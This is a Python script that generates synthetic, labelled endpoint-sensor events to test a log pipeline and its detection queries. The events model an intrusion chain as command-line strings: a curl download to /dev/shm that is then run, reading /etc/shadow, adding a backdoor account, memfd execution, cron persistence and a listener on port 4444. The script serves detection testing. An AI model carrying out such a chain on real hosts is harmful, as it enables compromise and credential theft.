#!/usr/bin/env python3
"""gen_events.py: write synthetic Defender-profile events, to test the AMA -> DCR ->
table -> KQL path before the sensor exists (and to regression-test it after).

Every event is marked synthetic: SensorVersion "synthetic-1" and
AdditionalFields {"synthetic": true}. Addresses are documentation ranges
(203.0.113.0/24, 198.51.100.0/24), so nothing here can be mistaken for real activity.

The scenario per host, in order: heartbeat; sshd -> bash login; sudo to root;
curl downloads to /dev/shm; chmod +x; the payload runs, looks up a name and connects
out; it reads /etc/shadow and adds an account; a fileless (memfd) exec; a cron file drop;
a changed sshd_config; a listener on 4444; process exits.

Usage:
  gen_events.py --dir /var/log/yelloweye --hosts 2 --rounds 1 [--group yelloweye-logreaders] [--gap]
  gen_events.py --stdout | validate_events.py -
"""
import argparse
import grp
import hashlib
import json
import os
import pathlib
import random
import stat
import sys
import uuid
from datetime import datetime, timedelta, timezone

# How a synthetic event is told from a real one, in two columns.
VERSION = "synthetic-1"
MARK = json.dumps({"synthetic": True})


# iso formats a time the way the sensor does: UTC, milliseconds, Z.
def iso(t):
    return t.strftime("%Y-%m-%dT%H:%M:%S.") + f"{t.microsecond // 1000:03d}Z"


# Host is one invented machine: its ids, its ReportId counter and the last process id handed
# out. Everything random comes from the one generator passed in, so a seed gives the same
# output again.
class Host:
    def __init__(self, name, rnd):
        self.name, self.rnd = name, rnd
        self.device_id = uuid.UUID(int=rnd.getrandbits(128)).hex
        self.boot_id = str(uuid.UUID(int=rnd.getrandbits(128)))
        self.seq = 0                        # a session begins with id 1, and reportid-gaps.kql counts from there
        self.pid = rnd.randint(2000, 9000)

    def next_pid(self):
        self.pid += self.rnd.randint(3, 40)
        return self.pid


# scenario returns the events of one round on one host, starting at t0. Inside it, emit
# appends one event and moves the clock on by a random part of a second; proc emits a
# ProcessCreated whose parent columns come from the parent's own event; actor returns the
# InitiatingProcess columns for an event caused by process p.
def scenario(h, t0, gap, secret=False):
    ev, t = [], t0

    def emit(action, **f):
        nonlocal t
        t += timedelta(milliseconds=h.rnd.randint(40, 900))
        h.seq += 1
        if gap and action == "FileModeChanged":
            h.seq += 3                      # deliberate hole for the ReportId gap query
        rec = {"TimeGenerated": iso(t), "DeviceName": h.name, "DeviceId": h.device_id, "SensorBootId": h.boot_id,
               "SensorVersion": VERSION, "ActionType": action, "ReportId": h.seq, "AdditionalFields": MARK}
        rec.update({k: v for k, v in f.items() if v is not None})
        ev.append(rec)
        return rec

    def proc(path, cmd, parent, user="analyst", uid=1001, login=1001, ses=7, file_name=None, comm=None, **extra):
        pid = h.next_pid()
        uniq = f"{h.boot_id[:8]}-{pid}-{int(t.timestamp() * 1000)}"
        base = path.rsplit("/", 1)[-1]
        rec = emit("ProcessCreated", FileName=file_name or base, FolderPath=path,
                   SHA256=hashlib.sha256(path.encode()).hexdigest(), FileSize=h.rnd.randint(30000, 900000),
                   ProcessId=pid, ProcessCommandLine=cmd, ProcessCreationTime=iso(t), ProcessUniqueId=uniq,
                   ProcessComm=(comm or base)[:15], ExecPath=extra.pop("exec_path", path),
                   ProcessCurrentDirectory=extra.pop("cwd", f"/home/{user}" if uid else "/root"),
                   ProcessTty=extra.pop("tty", "pts/0"), IsMemfdExec=extra.pop("memfd", False),
                   IsLoaderExec=False, AccountName=user, AccountUid=uid, LoginUid=login, LoginSessionId=ses,
                   InitiatingProcessFileName=parent["FileName"], InitiatingProcessFolderPath=parent["FolderPath"],
                   InitiatingProcessId=parent["ProcessId"], InitiatingProcessCommandLine=parent["ProcessCommandLine"],
                   InitiatingProcessCreationTime=parent["ProcessCreationTime"],
                   InitiatingProcessUniqueId=parent["ProcessUniqueId"],
                   InitiatingProcessAccountName=parent["AccountName"], **extra)
        rec["_ppid"] = parent["ProcessId"]
        return rec

    def actor(p):
        return dict(  # noqa: C408  keyword form reads like the column list
            InitiatingProcessFileName=p["FileName"], InitiatingProcessFolderPath=p["FolderPath"],
            InitiatingProcessId=p["ProcessId"], InitiatingProcessCommandLine=p["ProcessCommandLine"],
            InitiatingProcessCreationTime=p["ProcessCreationTime"], InitiatingProcessUniqueId=p["ProcessUniqueId"],
            InitiatingProcessAccountName=p["AccountName"], LoginUid=p.get("LoginUid"), LoginSessionId=p.get("LoginSessionId"))

    # the reference sensor's heartbeat fields, so the health queries can be tried on synthetic data
    emit("SensorHeartbeat", AdditionalFields=json.dumps({
        "synthetic": True, "Reason": "interval", "UptimeSec": 3600, "Modules": "process,file,network,kernel,logon", "ModulesMissing": "",
        "ProgramsMissing": "", "ActionsMissing": "", "Profile": "balanced", "ActionsOff": "FileOwnerChanged,FileSystemUnmounted,LogonSessionEnded", "Config": "builtin", "Snapshot": "full", "PidNamespace": "host", "ProcLookups": "on", "LogLinesDropped": 0, "LogBroken": 0, "Written": h.seq,
        "KernelSubmitted": h.seq, "KernelDropped": 0, "RateLimited": 0, "RecursionMisses": 0, "Unaccounted": 0, "DecodeErrors": 0,
        "OutputErrors": 0, "UnknownActors": 0, "SyscallsSkipped": 0, "ObjectMismatches": 0, "RingBytes": 8388608,
        "RingHighWater": 65536, "SelfCheck": "file:ok", "SelfChecksPassed": 60, "SelfChecksFailed": 0, "Uid": 990,
        "Kern": {"snapshot": "full", "verify_entry": False}}, separators=(",", ":")))
    sshd = {"FileName": "sshd", "FolderPath": "/usr/sbin/sshd", "ProcessId": 812, "ProcessCommandLine": "sshd: analyst [priv]",
            "ProcessCreationTime": iso(t - timedelta(days=3)), "ProcessUniqueId": f"{h.boot_id[:8]}-812-0", "AccountName": "root"}
    emit("LogonFailed", LogonType="RemoteInteractive", AccountName="analyst", RemoteIP="198.51.100.77",
         AdditionalFields=json.dumps({"synthetic": True, "Source": "audit", "FailureReason": "authentication", "Terminal": "ssh"}), **actor(sshd))
    emit("LogonSuccess", LogonType="RemoteInteractive", AccountName="analyst", AccountUid=1001, RemoteIP="198.51.100.77",
         AdditionalFields=json.dumps({"synthetic": True, "Source": "audit", "Terminal": "ssh"}), **actor(sshd))
    bash = proc("/usr/bin/bash", "-bash", sshd)
    sudo = proc("/usr/bin/sudo", "sudo -i", bash)
    rootsh = proc("/usr/bin/bash", "-bash", sudo, user="root", uid=0)
    creds = "-u deploy:NotARealSecret123 " if secret else ""   # --fake-secret: proves the DCR redaction end to end
    curl = proc("/usr/bin/curl", f"curl -fsSL {creds}http://203.0.113.7/x -o /dev/shm/x", rootsh, user="root", uid=0, cwd="/root")
    emit("ConnectionRequest", RemoteIP="203.0.113.7", RemotePort=80, LocalIP="198.51.100.20", LocalPort=h.rnd.randint(32768, 60999),
         Protocol="Tcp", **actor(curl))
    emit("FileCreated", FileName="x", FolderPath="/dev/shm/x", FileSize=48211, **actor(curl))
    emit("ProcessExited", ProcessId=curl["ProcessId"], ProcessUniqueId=curl["ProcessUniqueId"], FileName="curl", FolderPath="/usr/bin/curl")
    chmod = proc("/usr/bin/chmod", "chmod +x /dev/shm/x", rootsh, user="root", uid=0, cwd="/root")
    emit("FileModeChanged", FileName="x", FolderPath="/dev/shm/x", FileMode="0755", **actor(chmod))
    payload = proc("/dev/shm/x", "/dev/shm/x --beacon", rootsh, user="root", uid=0, cwd="/root")
    emit("ConnectionRequest", RemoteIP="203.0.113.7", RemotePort=443, LocalIP="198.51.100.20", LocalPort=h.rnd.randint(32768, 60999),
         Protocol="Tcp", **actor(payload))
    emit("DnsQuery", RemoteIP="198.51.100.53", RemotePort=53, RemoteUrl="cdn.example.net", Protocol="Udp",
         AdditionalFields=json.dumps({"synthetic": True, "QueryType": "A"}), **actor(payload))
    emit("SensitiveFileRead", FileName="shadow", FolderPath="/etc/shadow", **actor(payload))
    useradd = proc("/usr/sbin/useradd", "useradd -m -s /bin/bash svc-sync", payload, user="root", uid=0, cwd="/")
    emit("UserAccountCreated", AccountName="svc-sync",
         AdditionalFields=json.dumps({"synthetic": True, "Source": "audit", "Operation": "add-user"}), **actor(useradd))
    emit("FileModified", FileName="sshd_config", FolderPath="/etc/ssh/sshd_config", **actor(payload))
    emit("MemfdCreated", AdditionalFields=json.dumps({"synthetic": True, "memfd_name": "kworker"}), **actor(payload))
    proc("/memfd:kworker (deleted)", "[kworker/0:1]", payload, user="root", uid=0, cwd="/", exec_path="/dev/fd/4",
         memfd=True, tty="", file_name="memfd:kworker", comm="memfd:kworker")
    emit("FileCreated", FileName="sysupdate", FolderPath="/etc/cron.d/sysupdate", FileSize=61, **actor(payload))
    emit("ListeningConnectionCreated", LocalIP="0.0.0.0", LocalPort=4444, Protocol="Tcp", **actor(payload))
    emit("ProcessExited", ProcessId=payload["ProcessId"], ProcessUniqueId=payload["ProcessUniqueId"], FileName="x", FolderPath="/dev/shm/x")
    for e in ev:
        e.pop("_ppid", None)
    return ev


# append writes the lines to the file of the hour. It is run as root in a directory where another
# account may write, so it follows no symbolic link and changes the mode and the group only of what
# it made itself. A directory that belongs to somebody else is left alone: that is where an
# installed sensor writes, and synthetic events do not belong between real ones.
def append(directory, name, lines, gid):
    made = not directory.exists()
    directory.mkdir(parents=True, exist_ok=True)
    dfd = os.open(directory, os.O_RDONLY | os.O_DIRECTORY | os.O_NOFOLLOW)
    try:
        st = os.fstat(dfd)
        if st.st_uid != os.geteuid():
            sys.exit(f"{directory} belongs to uid {st.st_uid}, not to you: this looks like the directory of an installed sensor. Give another one with --dir")
        if made:
            os.fchown(dfd, -1, gid)
            os.fchmod(dfd, 0o750)
        try:
            fd = os.open(name, os.O_WRONLY | os.O_APPEND | os.O_CREAT | os.O_EXCL | os.O_NOFOLLOW, 0o640, dir_fd=dfd)
            os.fchown(fd, -1, gid)
            os.fchmod(fd, 0o640)
        except FileExistsError:
            try:
                fd = os.open(name, os.O_WRONLY | os.O_APPEND | os.O_NOFOLLOW | os.O_NONBLOCK, dir_fd=dfd)
            except OSError as e:
                sys.exit(f"{directory}/{name} is not a regular file of yours: {e.strerror}")
        with open(fd, "w", encoding="utf-8") as fh:      # append only: AMA tails the file
            st = os.fstat(fd)
            if not stat.S_ISREG(st.st_mode) or st.st_uid != os.geteuid():
                sys.exit(f"{directory}/{name} is not a regular file of yours")
            fh.write(lines)
    finally:
        os.close(dfd)


# main: rounds are five minutes apart and the last one starts five minutes ago. The events
# of all hosts are sorted by time and written to stdout, or appended to the file of the hour
# with the modes the agent's reader group needs.
def main():
    ap = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument("--dir", default="/var/log/yelloweye")
    ap.add_argument("--hosts", type=int, default=2)
    ap.add_argument("--rounds", type=int, default=1)
    ap.add_argument("--prefix", default="lab-sensor")
    ap.add_argument("--group", default="", help="group that may read the files (the AMA reader group)")
    ap.add_argument("--seed", type=int, default=None)
    ap.add_argument("--gap", action="store_true", help="skip ReportIds once per host, to exercise reportid-gaps.kql")
    ap.add_argument("--fake-secret", action="store_true", help="put a fake curl -u credential in one command line per round")
    ap.add_argument("--stdout", action="store_true")
    a = ap.parse_args()

    rnd = random.Random(a.seed)
    now = datetime.now(timezone.utc)
    hosts = [Host(f"{a.prefix}-{i + 1:02d}", rnd) for i in range(a.hosts)]
    events = []
    for r in range(a.rounds):
        for h in hosts:
            events += scenario(h, now - timedelta(minutes=5 * (a.rounds - r)), a.gap, a.fake_secret)
    events.sort(key=lambda e: e["TimeGenerated"])
    lines = "".join(json.dumps(e, separators=(",", ":"), ensure_ascii=False) + "\n" for e in events)

    if a.stdout:
        sys.stdout.write(lines)
        return 0
    d = pathlib.Path(a.dir)
    name = f"events-{now.strftime('%Y%m%d%H')}.json"
    append(d, name, lines, grp.getgrnam(a.group).gr_gid if a.group else -1)
    print(f"appended {len(events)} synthetic events for {len(hosts)} host(s) to {d / name}")
    return 0


if __name__ == "__main__":
    sys.exit(main())
